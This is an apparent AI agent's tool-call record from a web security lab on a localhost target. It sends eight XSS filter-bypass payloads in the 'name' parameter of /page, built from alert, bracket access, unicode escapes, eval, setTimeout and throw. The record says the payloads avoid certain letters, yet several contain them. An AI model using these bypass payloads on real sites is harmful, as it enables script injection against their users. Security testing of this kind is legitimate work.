# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试不含S/C/F/B/T字符的高级XSS绕过payload

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查高级绕过payload是否触发非817B响应或回显变化","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32846","concurrent":5,"keyword":"var name","max-body-size":2048,"method":"GET","paths":"/page\n/page\n/page\n/page\n/page\n/page\n/page\n/page","query-params":"name=alert`XSS`\nname=window[\"alert\"]`XSS`\nname=self[\"alert\"]`XSS`\nname=top[\"alert\"]`XSS`\nname=alert(\\u0058\\u0053\\u0053)\nname=eval(\"alert`XSS`\")\nname=setTimeout(\"alert`XSS`\")\nname=0;throw alert`XSS`","timeout":10},"human_readable_thought":"测试不含S/C/F/B/T字符的高级XSS绕过payload","identifier":"batch_page_name_advanced_bypass"}
```

